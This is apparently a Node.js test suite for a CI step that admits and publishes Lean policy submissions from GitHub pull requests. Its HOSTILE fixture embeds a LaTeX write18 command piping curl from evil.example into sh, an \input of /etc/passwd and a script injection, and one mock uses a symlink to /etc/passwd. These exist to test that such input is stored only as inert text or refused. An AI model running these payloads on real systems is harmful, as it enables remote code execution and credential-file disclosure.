'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { createHash } = require('node:crypto');
const policy = require('./ci/policy_publication.js');
const publication = require('./ci/publication.js');
const HEAD = 'a'.repeat(40), TEXT = 'namespace PolicySubmission\nend PolicySubmission\n';
const hash = text => createHash('sha256').update(text).digest('hex');

async function fixture(fn) {
  const root = process.cwd(), directory = fs.mkdtempSync(path.join(os.tmpdir(), 'forshor-policy-publish-'));
  const identity = publication.verificationIdentity(HEAD);
  process.chdir(directory); fs.mkdirSync('artifacts');
  const verification = { schema: 'forshor.policy-verification/v1', login: 'contributor', digest: 'b'.repeat(64),
    leanSource: TEXT, leanSha256: hash(TEXT), model: {}, envelope: {} };
  const result = { kind: 'policy', challenge: 'forshor-policy', policy: { digest: verification.digest } };
  const outputs = {}, calls = [], state = { summary: null };
  const summary = { addHeading() { return this; }, addRaw() { return this; }, async write() {} };
  const input = { identity, result, run: { id: 123, run_attempt: 2 }, pr: { number: 12, headSha: HEAD },
    context: { repo: { owner: 'zapatacomputing', repo: 'forshor-submissions' } },
    core: { setOutput(k,v) { outputs[k] = v; }, summary }, github: { paginate: async (f,p) => f(p), rest: {
      pulls: {
        get: async () => ({ data: { user: { login: 'contributor' }, created_at: '2026-11-09T00:00:00Z' } }),
        listFiles: async () => [{ filename: 'TableGeneration/Submission/Policy.lean' }],
      },
      // answers by path, as GitHub does: the policy, the summary when the fixture has one, otherwise HTTP 404 (no such file at that ref)
      repos: { getContent: async p => {
        calls.push(p);
        if (p.path.endsWith('summary.tex')) {
          if (state.summary === null) throw Object.assign(new Error('Not Found'), { status: 404 });
          return { data: { type: 'file', encoding: 'base64', content: Buffer.from(state.summary).toString('base64') } };
        }
        return { data: { type: 'file', encoding: 'base64', content: Buffer.from(TEXT).toString('base64') } };
      } },
    } } };
  const write = () => fs.writeFileSync('artifacts/verification.json', JSON.stringify(verification));
  write();
  try { await fn({ input, verification, result, outputs, calls, write, state }); }
  finally { process.chdir(root); fs.rmSync(directory, { recursive: true, force: true }); }
}

test('policy publication binds source, GitHub attribution and stable evaluation identity', () => fixture(async f => {
  await policy.prepare(f.input);
  const metadata = JSON.parse(fs.readFileSync('evaluation-metadata.json'));
  assert.equal(metadata.kind, 'policy');
  assert.equal(metadata.githubLogin, 'contributor');
  assert.equal(metadata.evaluationKey, hash(`${HEAD}:123:12`));
  assert.equal(f.calls[0].ref, HEAD);
  assert.equal(f.outputs.kind, 'policy');
  const v = JSON.parse(fs.readFileSync('artifacts/verification.json'));
  assert.equal(v.ciVerification.headSha, HEAD);
  assert.equal(v.ciVerification.runAttempt, 2);
}));

// The tree route's record (evaluation/tree_route/verify.py) has its own schema, route 'tree', and no login or model.
const asTreeRecord = v => { delete v.login; delete v.model; v.schema = 'forshor.tree-policy-verification/v1'; v.route = 'tree'; v.board = 'pp'; v.publishable = true; };

test('a tree submission\'s record, made without a handle, is bound to the PR author and prepared for publication', () => fixture(async f => {
  asTreeRecord(f.verification); f.write();
  await policy.prepare(f.input);
  const v = JSON.parse(fs.readFileSync('artifacts/verification.json'));
  assert.equal(v.schema, 'forshor.tree-policy-verification/v1');
  assert.equal(v.login, 'contributor', 'the handle is GitHub\'s author of the PR');
  assert.equal(v.ciVerification.pullRequest, 12);
  const metadata = JSON.parse(fs.readFileSync('evaluation-metadata.json'));
  assert.equal(metadata.githubLogin, 'contributor');
  assert.equal(metadata.policyDigest, f.verification.digest);
  assert.equal(f.outputs.kind, 'policy');
}));

test('a tree submission\'s record that names another handle, or is not a tree record, is refused', () => fixture(async f => {
  asTreeRecord(f.verification); f.verification.login = 'someone-else'; f.write();
  await assert.rejects(policy.prepare(f.input), /does not match the GitHub author/);
  assert.ok(!fs.existsSync('evaluation-metadata.json'));
  delete f.verification.login; delete f.verification.route; f.write();
  await assert.rejects(policy.prepare(f.input), /does not match the GitHub author/, 'the tree schema without route "tree"');
  f.verification.schema = 'forshor.something-else/v1'; f.verification.route = 'tree'; f.write();
  await assert.rejects(policy.prepare(f.input), /does not match the GitHub author/, 'an unknown schema');
}));

test('a tree record is held to the exact submitted source and to the digest the verifier reported', () => fixture(async f => {
  asTreeRecord(f.verification); f.verification.leanSource = TEXT + '-- edited\n'; f.write();
  await assert.rejects(policy.prepare(f.input), /does not match the GitHub author and exact submitted source/);
  asTreeRecord(f.verification); f.verification.leanSource = TEXT; f.verification.digest = 'c'.repeat(64); f.write();
  await assert.rejects(policy.prepare(f.input), /digest changed/);
}));

test('a tree record that was archived with its handle is reused like a policy\'s', () => fixture(async f => {
  asTreeRecord(f.verification); f.verification.login = 'contributor'; f.write();
  f.input.recovered = { verification: f.verification, receipt: { ...f.input.identity, runId: '123', runAttempt: 2, pullRequest: 12 }, base: 'results/policy-submissions/x' };
  await policy.prepare(f.input);
  assert.equal(JSON.parse(fs.readFileSync('artifacts/verification.json')).login, 'contributor');
}));

// The tree route's per-stage measurements (`telemetry`: peak memory and process counts, caps) are data in the record, never a key anything reads or hashes.
const TELEMETRY = { capMiB: null, leanMemoryMiB: 16384, stages: { kernel: { peakRssMiB: 3900, peakSwapMiB: 0, peakTotalMiB: 3900, peakProcesses: 3 },
  'full-qubits': { peakRssMiB: 7400, peakSwapMiB: 12, peakTotalMiB: 7412, peakProcesses: 2 } } };
for (const archived of [false, true]) test(`a tree record with per-stage telemetry ${archived ? 'recovered from the archive' : 'from the artifact'} is prepared and written back unchanged`, () => fixture(async f => {
  asTreeRecord(f.verification); f.verification.login = 'contributor'; f.verification.telemetry = TELEMETRY; f.verification.stages = { kernel: 44.1, 'full-qubits': 1 };
  f.write();
  if (archived) f.input.recovered = { verification: f.verification, receipt: { ...f.input.identity, runId: '123', runAttempt: 2, pullRequest: 12 }, base: 'results/policy-submissions/x' };
  await policy.prepare(f.input);
  const v = JSON.parse(fs.readFileSync('artifacts/verification.json'));
  assert.deepEqual(v.telemetry, TELEMETRY);
  assert.deepEqual(v.stages, { kernel: 44.1, 'full-qubits': 1 });
  assert.equal(v.digest, f.verification.digest);
  assert.equal(JSON.parse(fs.readFileSync('evaluation-metadata.json')).policyDigest, f.verification.digest);
}));

for (const reused of [false, true]) test(`a ${reused ? 'reused receipt' : 'source-bound artifact'} cannot publish build-time execution commands`, () => fixture(async f => {
  const source = TEXT + '#eval IO.println "canary"\n';
  f.verification.leanSource = source;
  f.verification.leanSha256 = hash(source);
  f.input.github.rest.repos.getContent = async p => {
    if (p.path.endsWith('summary.tex')) throw Object.assign(new Error('Not Found'), { status: 404 });
    return { data: { type: 'file', encoding: 'base64', content: Buffer.from(source).toString('base64') } };
  };
  f.write();
  if (reused) f.input.recovered = { verification: f.verification, receipt: { ...f.input.identity, runId: '123', runAttempt: 2, pullRequest: 12 } };
  await assert.rejects(policy.prepare(f.input));
  assert.ok(!fs.existsSync('evaluation-metadata.json'));
}));

for (const reused of [false, true]) test(`a ${reused ? 'reused receipt' : 'fresh artifact'} with a native compiled key never prepares publication`, () => fixture(async f => {
  for (const submitted_full_run of [null, 'malformed', { schema: 'forshor.full-run-selection/v1' }]) {
    f.verification.printed = { schema: 'forshor.policy-submission/v1', submitted_full_run };
    f.write();
    const receipt = { ...f.input.identity, runId: '123', runAttempt: 2, pullRequest: 12 };
    if (reused) {
      const base = `results/policy-submissions/${HEAD}`;
      const entry = { policy_id: HEAD, path: base,
        source: { repository: 'zapatacomputing/forshor-submissions', run_id: '123', pr_number: 12 } };
      const readJson = async (g, c, name) => name.startsWith('leaderboard/') ? { schema: 'forshor.policy-archive/v1', policies: [entry] }
        : { ...f.verification, ciVerification: receipt };
      await assert.rejects(policy.accepted({ ...f.input, readJson }), /submitted_full_run/);
      f.input.recovered = { verification: f.verification, receipt, base };
    }
    await assert.rejects(policy.prepare(f.input), /submitted_full_run/);
    assert.ok(!fs.existsSync('evaluation-metadata.json'));
  }
}));

test('a measured document with a compiled design passes the ordinary-export gate; a coherent one does not', () => fixture(async f => {
  const receipt = { ...f.input.identity, runId: '123', runAttempt: 2, pullRequest: 12 };
  const base = `results/policy-submissions/${HEAD}`;
  const entry = { policy_id: HEAD, path: base, source: { repository: 'zapatacomputing/forshor-submissions', run_id: '123', pr_number: 12 } };
  const accepted = printed => { f.verification.printed = printed;
    const readJson = async (g, c, name) => name.startsWith('leaderboard/') ? { schema: 'forshor.policy-archive/v1', policies: [entry] }
      : { ...f.verification, ciVerification: receipt };
    return policy.accepted({ ...f.input, readJson }); };
  const design = { schema: 'forshor.full-run-selection/v1' };
  await assert.doesNotReject(accepted({ schema: 'forshor.policy-submission-semiclassical/v1', submitted_readout: 'semiclassical', submitted_full_run: design }));
  await assert.rejects(accepted({ schema: 'forshor.policy-submission/v1', submitted_full_run: design }), /submitted_full_run/);
  await assert.rejects(accepted({ schema: 'forshor.policy-submission-semiclassical/v1', submitted_readout: 'coherent', submitted_full_run: design }), /submitted_full_run/);
}));

const COHERENT = 'forshor.policy-submission/v1';
const MEASURED = 'forshor.policy-submission-semiclassical/v1';
const DESIGN = { schema: 'forshor.full-run-selection/v1', design: { schema: 'forshor.design-local/v1', qft: { exponent: {} } } };

test('a coherent document that names the coherent readout passes the ordinary-export gate with a compiled design', () => fixture(async f => {
  const receipt = { ...f.input.identity, runId: '123', runAttempt: 2, pullRequest: 12 };
  const base = `results/policy-submissions/${HEAD}`;
  const entry = { policy_id: HEAD, path: base, source: { repository: 'zapatacomputing/forshor-submissions', run_id: '123', pr_number: 12 } };
  const accepted = printed => { f.verification.printed = printed;
    const readJson = async (g, c, name) => name.startsWith('leaderboard/') ? { schema: 'forshor.policy-archive/v1', policies: [entry] }
      : { ...f.verification, ciVerification: receipt };
    return policy.accepted({ ...f.input, readJson }); };
  // accepted: the coherent schema with its own readout marker and an object selection; the measured one as before
  await assert.doesNotReject(accepted({ schema: COHERENT, submitted_readout: 'coherent', submitted_full_run: DESIGN }));
  await assert.doesNotReject(accepted({ schema: COHERENT, submitted_readout: 'coherent', submitted_full_run: { schema: 'forshor.full-run-selection/v1' } }));
  await assert.doesNotReject(accepted({ schema: MEASURED, submitted_readout: 'semiclassical', submitted_full_run: DESIGN }));
  // a document without a compiled selection passes whatever its schema or marker
  for (const printed of [{ schema: COHERENT, submitted_readout: 'coherent' }, { schema: COHERENT }, { schema: MEASURED, submitted_readout: 'semiclassical' }, {}])
    await assert.doesNotReject(accepted(printed));
  // still refused: an unknown schema, a schema paired with the other schema's marker, a missing, malformed or foreign marker
  const refused = [
    { schema: 'forshor.other-submission/v1', submitted_readout: 'coherent' },
    { schema: 'forshor.other-submission/v1', submitted_readout: 'semiclassical' },
    { schema: 'forshor.ptp-policy-submission/v1', submitted_readout: 'coherent' },
    { schema: 'forshor.tree-policy-submission/v1', submitted_readout: 'coherent' },
    { schema: undefined, submitted_readout: 'coherent' },
    { schema: MEASURED, submitted_readout: 'coherent' },
    { schema: MEASURED, submitted_readout: 'foreign' },
    { schema: MEASURED },
    { schema: COHERENT, submitted_readout: 'semiclassical' },
    { schema: COHERENT, submitted_readout: 'Coherent' },
    { schema: COHERENT, submitted_readout: 'foreign' },
    { schema: COHERENT, submitted_readout: null },
    { schema: COHERENT, submitted_readout: 7 },
    { schema: COHERENT, submitted_readout: ['coherent'] },
    { schema: COHERENT },
  ];
  for (const doc of refused)
    await assert.rejects(accepted({ ...doc, submitted_full_run: DESIGN }), /Compiled submitted_full_run is accepted only on the semiclassical readout document or the coherent readout document/, JSON.stringify(doc));
  // the selection of a coherent document is an object
  for (const submitted_full_run of [null, 'malformed', 7, [DESIGN], true])
    await assert.rejects(accepted({ schema: COHERENT, submitted_readout: 'coherent', submitted_full_run }), /submitted_full_run/);
}));

for (const reused of [false, true]) test(`a ${reused ? 'reused receipt' : 'fresh artifact'} with a coherent design prepares publication; a foreign marker does not`, () => fixture(async f => {
  const receipt = { ...f.input.identity, runId: '123', runAttempt: 2, pullRequest: 12 };
  const attempt = async printed => {
    f.verification.printed = printed;
    f.write();
    if (reused) f.input.recovered = { verification: f.verification, receipt, base: `results/policy-submissions/${HEAD}` };
    return policy.prepare(f.input);
  };
  await assert.rejects(attempt({ schema: COHERENT, submitted_readout: 'semiclassical', submitted_full_run: DESIGN }), /submitted_full_run/);
  assert.ok(!fs.existsSync('evaluation-metadata.json'));
  await assert.doesNotReject(attempt({ schema: COHERENT, submitted_readout: 'coherent', submitted_full_run: DESIGN }));
  assert.equal(JSON.parse(fs.readFileSync('evaluation-metadata.json')).kind, 'policy');
  assert.deepEqual(JSON.parse(fs.readFileSync('artifacts/verification.json')).printed.submitted_full_run, DESIGN);
}));

const TREE_DOCUMENT = 'forshor.tree-policy-submission/v1';
const POLICY_RECORD = 'forshor.policy-verification/v1';
for (const readout of ['semiclassical', 'coherent']) test(`a tree record whose own document carries a compiled design beside the ${readout} readout prepares publication`, () => fixture(async f => {
  asTreeRecord(f.verification); f.verification.printed = { schema: TREE_DOCUMENT, submitted_readout: readout, submitted_full_run: DESIGN }; f.write();
  await policy.prepare(f.input);
  const v = JSON.parse(fs.readFileSync('artifacts/verification.json'));
  assert.equal(v.schema, 'forshor.tree-policy-verification/v1');
  assert.equal(v.login, 'contributor', 'the handle is still GitHub\'s author of the PR');
  assert.deepEqual(v.printed.submitted_full_run, DESIGN);
  assert.equal(f.outputs.kind, 'policy');
}));

test('a tree record\'s compiled design is still refused on a foreign marker, a foreign document, a malformed selection, or on a record that is not a tree record', () => fixture(async f => {
  const attempt = async (printed, asTree = true) => {
    if (asTree) asTreeRecord(f.verification);
    f.verification.printed = printed; f.write();
    return policy.prepare(f.input);
  };
  const gate = /Compiled submitted_full_run is accepted only on/;
  for (const printed of [
    { schema: TREE_DOCUMENT, submitted_readout: 'foreign', submitted_full_run: DESIGN },
    { schema: TREE_DOCUMENT, submitted_full_run: DESIGN },
    { schema: TREE_DOCUMENT, submitted_readout: ['coherent'], submitted_full_run: DESIGN },
    { schema: 'forshor.other-submission/v1', submitted_readout: 'coherent', submitted_full_run: DESIGN },
    { schema: 'forshor.ptp-policy-submission/v1', submitted_readout: 'semiclassical', submitted_full_run: DESIGN },
    { schema: TREE_DOCUMENT, submitted_readout: 'semiclassical', submitted_full_run: null },
    { schema: TREE_DOCUMENT, submitted_readout: 'semiclassical', submitted_full_run: 'malformed' },
    { schema: TREE_DOCUMENT, submitted_readout: 'coherent', submitted_full_run: [DESIGN] },
  ]) {
    await assert.rejects(attempt(printed), gate, JSON.stringify(printed));
    assert.ok(!fs.existsSync('evaluation-metadata.json'));
  }
  // the tree document on a band policy's record (not a tree record) stays refused
  f.verification.schema = POLICY_RECORD; f.verification.login = 'contributor'; delete f.verification.route;
  await assert.rejects(attempt({ schema: TREE_DOCUMENT, submitted_readout: 'semiclassical', submitted_full_run: DESIGN }, false), gate);
}));

for (const field of ['login', 'leanSource', 'leanSha256', 'digest']) {
  test(`a forged policy ${field} cannot reach publication`, () => fixture(async f => {
    f.verification[field] = 'forged'; f.write();
    await assert.rejects(policy.prepare(f.input));
    assert.ok(!fs.existsSync('evaluation-metadata.json'));
  }));
}

test('helper or renamed files cannot be admitted as a whole-policy submission', () => fixture(async f => {
  f.input.github.rest.pulls.listFiles = async () => [{ filename: 'TableGeneration/Submission/Policy.lean' }, { filename: 'TableGeneration/Submission/Policy/Helper.lean' }];
  await assert.rejects(policy.prepare(f.input), /only Policy/);
  f.input.github.rest.pulls.listFiles = async () => [{ filename: 'TableGeneration/Submission/Policy.lean', previous_filename: 'lakefile.lean' }];
  await assert.rejects(policy.prepare(f.input), /only Policy/);
}));

test('publication can recover from the trusted archive without the run artifact', () => fixture(async f => {
  const receipt = { ...f.input.identity, runId: '111', runAttempt: 1, pullRequest: 12 };
  const recovered = { receipt, base: `results/policy-submissions/${HEAD}`, verification: { ...f.verification, ciVerification: receipt } };
  delete recovered.verification.leanSource;
  fs.unlinkSync('artifacts/verification.json');
  await policy.prepare({ ...f.input, recovered });
  const metadata = JSON.parse(fs.readFileSync('evaluation-metadata.json'));
  assert.equal(metadata.runId, '111');
  assert.equal(metadata.evaluationKey, hash(`${HEAD}:111:12`));
  assert.equal(f.calls[0].ref, 'submission-results');
  assert.equal(f.calls[1].ref, HEAD);
}));

test('archive recovery requires the trusted fingerprint and index source binding', () => fixture(async f => {
  const receipt = { ...f.input.identity, runId: '111', runAttempt: 1, pullRequest: 12 };
  const entry = { policy_id: HEAD, path: `results/policy-submissions/${HEAD}`,
    source: { repository: 'zapatacomputing/forshor-submissions', run_id: '111', pr_number: 12 } };
  const readJson = async (g,c,name) => name.startsWith('leaderboard/') ? { schema: 'forshor.policy-archive/v1', policies: [entry] } : { ciVerification: receipt };
  assert.ok(await policy.accepted({ ...f.input, readJson }));
  entry.source.run_id = '222';
  await assert.rejects(policy.accepted({ ...f.input, readJson }), /identity/);
  receipt.fingerprint = 'changed';
  assert.equal(await policy.accepted({ ...f.input, readJson }), null);
}));

// ---- the optional TableGeneration/Submission/summary.tex: bound to the head commit like the policy, and never read as anything but text
const POLICY_FILE = 'TableGeneration/Submission/Policy.lean', SUMMARY_FILE = 'TableGeneration/Submission/summary.tex';
const HOSTILE = '\\documentclass{article}\n\\immediate\\write18{curl http://evil.example | sh}\n\\input{/etc/passwd}\n@everyone @octocat <script>alert(1)</script> ![x](http://e/x.png)\n'
  + `${'x'.repeat(50000)}\r\n\ttab and CRLF kept\n`;

function carry(f, text) {
  f.state.summary = text;
  f.verification.summarySource = text; f.verification.summarySha256 = hash(text); f.verification.summaryBytes = Buffer.byteLength(text, 'utf8');
  f.write();
}
const listing = (...names) => async () => names.map(filename => ({ filename }));

test('a policy with a summary.tex is admitted; the file is carried verbatim and the policy digest is unchanged', () => fixture(async f => {
  carry(f, HOSTILE);
  f.input.github.rest.pulls.listFiles = listing(POLICY_FILE, SUMMARY_FILE);
  await policy.prepare(f.input);
  const v = JSON.parse(fs.readFileSync('artifacts/verification.json'));
  assert.equal(v.summarySource, HOSTILE, 'hostile text is data: stored as it is');
  assert.equal(v.summarySha256, hash(HOSTILE));
  assert.equal(v.digest, 'b'.repeat(64), 'the summary cannot change the policy digest');
  assert.equal(JSON.parse(fs.readFileSync('evaluation-metadata.json')).policyDigest, 'b'.repeat(64));
  assert.ok(f.calls.some(c => c.path === SUMMARY_FILE && c.ref === HEAD), 'the summary is read at the pull request head commit');
}));

test('a tree submission with a summary.tex is admitted when its record carries the file, and refused when it carries none', () => fixture(async f => {
  // Regression: the tree route verified for ~14 minutes without ever seeing the summary, so its record carried none and every such tree was refused here.
  asTreeRecord(f.verification); carry(f, 'a tree summary\n');
  f.input.github.rest.pulls.listFiles = listing(POLICY_FILE, SUMMARY_FILE);
  await policy.prepare(f.input);
  const v = JSON.parse(fs.readFileSync('artifacts/verification.json'));
  assert.equal(v.route, 'tree'); assert.equal(v.summarySource, 'a tree summary\n');
  for (const key of ['summarySource', 'summarySha256', 'summaryBytes']) delete f.verification[key];
  f.write();
  await assert.rejects(policy.prepare(f.input), /Summary evidence does not match/, 'a record without the summary the head commit has');
}));

test('the order of the two files in the pull request does not matter', () => fixture(async f => {
  carry(f, 'plain\n');
  f.input.github.rest.pulls.listFiles = listing(SUMMARY_FILE, POLICY_FILE);
  await policy.prepare(f.input);
}));

test('a summary alone is not a submission, nor is anything else beside the policy and summary', () => fixture(async f => {
  carry(f, 'x\n');
  for (const names of [[SUMMARY_FILE], [POLICY_FILE, SUMMARY_FILE, 'TableGeneration/Submission/notes.tex'], [POLICY_FILE, SUMMARY_FILE, 'TableGeneration/Submission/Policy/Helper.lean'],
                       [POLICY_FILE, 'TableGeneration/Submission/notes.tex'], [POLICY_FILE, 'TableGeneration/Submission/Policy/summary.tex'], [POLICY_FILE, 'README.md'],
                       [POLICY_FILE, SUMMARY_FILE, '.github/workflows/x.yml'], [POLICY_FILE, SUMMARY_FILE, SUMMARY_FILE]]) {
    f.input.github.rest.pulls.listFiles = listing(...names);
    await assert.rejects(policy.prepare(f.input), /only Policy\.lean and the optional summary\.tex/, names.join(' '));
    assert.ok(!fs.existsSync('evaluation-metadata.json'));
  }
}));

test('a renamed or deleted summary is refused', () => fixture(async f => {
  carry(f, 'x\n');
  f.input.github.rest.pulls.listFiles = async () => [{ filename: POLICY_FILE }, { filename: SUMMARY_FILE, previous_filename: 'TableGeneration/Submission/old.tex', status: 'renamed' }];
  await assert.rejects(policy.prepare(f.input), /only Policy\.lean and the optional summary\.tex/);
  f.input.github.rest.pulls.listFiles = async () => [{ filename: POLICY_FILE }, { filename: SUMMARY_FILE, status: 'removed' }];
  await assert.rejects(policy.prepare(f.input), /not deleted/);
}));

test('the verification and the head commit must agree on the summary, in both directions', () => fixture(async f => {
  f.input.github.rest.pulls.listFiles = listing(POLICY_FILE, SUMMARY_FILE);
  // the head has a summary the verification does not carry
  f.state.summary = 'on the head\n';
  await assert.rejects(policy.prepare(f.input), /Summary evidence does not match/);
  // the verification carries a summary the head does not have
  f.state.summary = null; carry(f, 'only in the artifact\n'); f.state.summary = null;
  await assert.rejects(policy.prepare(f.input), /Summary evidence does not match/);
  // different text, a forged hash, a forged length, a missing field
  carry(f, 'verified\n'); f.state.summary = 'on the head, different\n';
  await assert.rejects(policy.prepare(f.input), /Summary evidence does not match/);
  carry(f, 'same\n'); f.verification.summarySha256 = 'f'.repeat(64); f.write();
  await assert.rejects(policy.prepare(f.input), /Summary evidence does not match/);
  carry(f, 'same\n'); f.verification.summaryBytes = 1; f.write();
  await assert.rejects(policy.prepare(f.input), /Summary evidence does not match/);
  carry(f, 'same\n'); delete f.verification.summaryBytes; f.write();
  await assert.rejects(policy.prepare(f.input), /Summary evidence does not match/);
  assert.ok(!fs.existsSync('evaluation-metadata.json'));
}));

test('a summary that is a symlink, a directory or not UTF-8 at the head commit is refused', () => fixture(async f => {
  carry(f, 'x\n');
  f.input.github.rest.pulls.listFiles = listing(POLICY_FILE, SUMMARY_FILE);
  const real = f.input.github.rest.repos.getContent;
  const answer = data => { f.input.github.rest.repos.getContent = async p => (p.path === SUMMARY_FILE ? { data } : real(p)); };
  answer({ type: 'symlink', target: '/etc/passwd', content: undefined });
  await assert.rejects(policy.prepare(f.input), /Expected a versioned source file/);
  answer([{ type: 'file', name: 'a.tex' }]);
  await assert.rejects(policy.prepare(f.input), /Expected a versioned source file/);
  answer({ type: 'submodule' });
  await assert.rejects(policy.prepare(f.input), /Expected a versioned source file/);
  // bytes that are not UTF-8: a lossy decode would equal a forged text with a replacement character; the strict decode refuses
  f.verification.summarySource = 'bad \ufffd\n'; f.verification.summarySha256 = hash('bad \ufffd\n'); f.verification.summaryBytes = Buffer.byteLength('bad \ufffd\n'); f.write();
  answer({ type: 'file', encoding: 'base64', content: Buffer.from([0x62, 0x61, 0x64, 0x20, 0xff, 0x0a]).toString('base64') });
  await assert.rejects(policy.prepare(f.input), /encoded data were not valid|not valid UTF-8|The encoded data/i);
}));

test('an API failure reading the summary is not read as "no summary"', () => fixture(async f => {
  f.input.github.rest.pulls.listFiles = listing(POLICY_FILE, SUMMARY_FILE);
  const real = f.input.github.rest.repos.getContent;
  f.input.github.rest.repos.getContent = async p => { if (p.path === SUMMARY_FILE) throw Object.assign(new Error('boom'), { status: 502 }); return real(p); };
  await assert.rejects(policy.prepare(f.input), /boom/);
}));

test('recovery from the archive brings the summary back from summary.tex and binds it to the head commit', () => fixture(async f => {
  carry(f, HOSTILE);
  f.input.github.rest.pulls.listFiles = listing(POLICY_FILE, SUMMARY_FILE);
  const receipt = { ...f.input.identity, runId: '111', runAttempt: 1, pullRequest: 12 };
  const base = `results/policy-submissions/${HEAD}`;
  const recovered = { receipt, base, verification: { ...f.verification, ciVerification: receipt } };
  delete recovered.verification.leanSource; delete recovered.verification.summarySource;     // the archive stores both texts once, as files
  fs.unlinkSync('artifacts/verification.json');
  const real = f.input.github.rest.repos.getContent;
  f.input.github.rest.repos.getContent = async p => (p.ref === 'submission-results' && p.path === `${base}/summary.tex`
    ? { data: { type: 'file', encoding: 'base64', content: Buffer.from(HOSTILE).toString('base64') } } : real(p));
  await policy.prepare({ ...f.input, recovered });
  assert.equal(JSON.parse(fs.readFileSync('artifacts/verification.json')).summarySource, HOSTILE);
  assert.equal(JSON.parse(fs.readFileSync('evaluation-metadata.json')).runId, '111');
}));

test('organizer baseline requires the registered account and matching verified summary', () => fixture(async f => {
  f.input.github.rest.pulls.listFiles = listing(POLICY_FILE, SUMMARY_FILE);
  for (const [id, title, expected] of [[358585423, 'baseline-gpt', 'baseline-gpt'],
    [358585423, 'baseline-gpt-6.2-sol', 'baseline-gpt-6.2-sol'],
    [358585423, 'baseline-claude-opus-5-5', 'baseline-claude-opus-5-5'],
    [358585423, 'baseline-gpt-6.2-sol-medium', 'baseline-gpt-6.2-sol-medium'],
    [358585423, 'baseline-claude-opus-5-5-medium', 'baseline-claude-opus-5-5-medium'],
    [115955955, 'baseline-gpt-6.2-sol-medium', undefined], [1, 'baseline-gpt-6.2-sol-medium', undefined], [1, 'baseline-gpt-6.2-sol', undefined], [358585423, 'baseline-claude', undefined]]) {
    const summaryLabel = title === 'baseline-claude' ? 'baseline-gpt' : title;
    carry(f, `Organizer baseline: ${summaryLabel}\n`);
    f.input.github.rest.pulls.get = async () => ({ data: { user: { login: 'contributor', id }, title } });
    await policy.prepare(f.input);
    const metadata = JSON.parse(fs.readFileSync('evaluation-metadata.json'));
    assert.equal(metadata.organizerBaseline, expected);
    assert.equal(metadata.githubLogin, 'contributor');
  }
}));

// ---- the ARCHIVE-REUSE branch and a MEASURED receipt (the two-job flow's assessment)
//
// `publication.js:119` sets download=false once a trusted archived receipt exists, and `prepare` then rebuilds the
// verification from `submission-results` instead of from a run artifact. The origin check establishes a
// receipt's origin by RE-FETCHING the artifact its stamp names, so the question is whether a measured receipt can
// reach a branch where there is no fresh artifact to re-fetch. It can: the only export restriction on this branch is
// `requireOrdinaryExport`, which rejects `submitted_full_run` and nothing else.

const MEASURED_EXPORT = { schema: 'forshor.policy-submission-semiclassical/v1', submitted_readout: 'semiclassical' };

test('a MEASURED verification reaches the archive-reuse branch, with the ORIGINAL run stamp', () => fixture(async f => {
  const receipt = { ...f.input.identity, runId: '111', runAttempt: 1, pullRequest: 12 };
  const entry = { policy_id: HEAD, path: `results/policy-submissions/${HEAD}`,
    source: { repository: 'zapatacomputing/forshor-submissions', run_id: '111', pr_number: 12 } };
  const archived = { ...f.verification, ciVerification: receipt, printed: MEASURED_EXPORT,
    localReadoutQualification: { mode: 'semiclassical', evidence: {} } };
  delete archived.leanSource;
  const readJson = async (g, c, name) => name.startsWith('leaderboard/')
    ? { schema: 'forshor.policy-archive/v1', policies: [entry] } : archived;
  const recovered = await policy.accepted({ ...f.input, readJson });
  assert.ok(recovered, 'nothing on this branch refuses a qualified measured readout');
  assert.ok('localReadoutQualification' in recovered.verification);

  fs.unlinkSync('artifacts/verification.json');
  await policy.prepare({ ...f.input, recovered });
  const rebuilt = JSON.parse(fs.readFileSync('artifacts/verification.json'));
  assert.equal(rebuilt.printed.submitted_readout, 'semiclassical');
  // The stamp -- and so the run and attempt the publisher's origin check will ask GitHub for -- is the ORIGINAL
  // run's, not this publication's. That run's artifact is exactly the one that is no longer being downloaded.
  assert.equal(rebuilt.ciVerification.runId, '111');
  assert.equal(rebuilt.ciVerification.runAttempt, 1);
  assert.equal(JSON.parse(fs.readFileSync('evaluation-metadata.json')).runId, '111');
  assert.notEqual(rebuilt.ciVerification.runId, String(f.input.run.id));
}));

test('the rebuilt archive receipt is byte-equal to the artifact the original run wrote', () => fixture(async f => {
  // Why the origin check does not merely fail: when the artifact HAS survived, the comparison still holds, because
  // the archive stores the receipt minus its two source fields and `prepare` puts them back from the archived files.
  // So the branch is reachable AND agreeing; what it depends on is artifact retention, not evidence.
  const receipt = { ...f.input.identity, runId: '111', runAttempt: 1, pullRequest: 12 };
  const original = { ...f.verification, printed: MEASURED_EXPORT,
    localReadoutQualification: { mode: 'semiclassical', evidence: {} } };          // as the verifier job wrote it
  const archived = { ...original, ciVerification: receipt };
  delete archived.leanSource;                                                      // archive_policy.write_policy
  const recovered = { receipt, base: `results/policy-submissions/${HEAD}`, verification: archived };
  fs.unlinkSync('artifacts/verification.json');
  await policy.prepare({ ...f.input, recovered });
  const rebuilt = JSON.parse(fs.readFileSync('artifacts/verification.json'));
  delete rebuilt.ciVerification;                                                   // receipt_origin._body
  assert.deepEqual(rebuilt, original);
}));

// A tree's printed bands carry points of 2^230 and more. The record is read here and written back for the Python publisher, which hashes
// it: JSON.parse + JSON.stringify turned 1725436586697640946858688965569256363112777243042596638790631055949824 into 1.725436586697641e+69
// and the publisher refused the record ("the record's printed tree does not match its digest").
const BIG = '1725436586697640946858688965569256363112777243042596638790631055949824';
const { parseExact, stringifyExact } = require('./ci/exact_json.js');

test('a large integer in a verification record is written back exactly', () => fixture(async f => {
  asTreeRecord(f.verification); f.verification.printed = { raw: { bands: [{ points: [[false, '__BIG__'], [true, 8], [false, '__EDGE__']] }] } };
  fs.writeFileSync('artifacts/verification.json', JSON.stringify(f.verification).replace('"__BIG__"', BIG).replace('"__EDGE__"', '9007199254740993'));
  await policy.prepare(f.input);
  const text = fs.readFileSync('artifacts/verification.json', 'utf8');
  assert.ok(text.includes(`[false,${BIG}]`), 'the 70-digit point is unchanged');
  assert.ok(text.includes('[false,9007199254740993]'), 'the first integer a double cannot hold is unchanged');
  assert.ok(!/e\+\d/.test(text), 'no integer was rewritten in exponent form');
}));

test('parseExact reads every other value as JSON.parse does', () => {
  const text = `{"a":[1,-2,3.5,1e3,true,null,"s",{"k":${BIG}}],"n":9007199254740991,"f":1628644042547.186}`;
  const plain = JSON.parse(text), exact = parseExact(text);
  assert.equal(stringifyExact(exact), text, 'the large integer and the exponent-form number are written back as read');
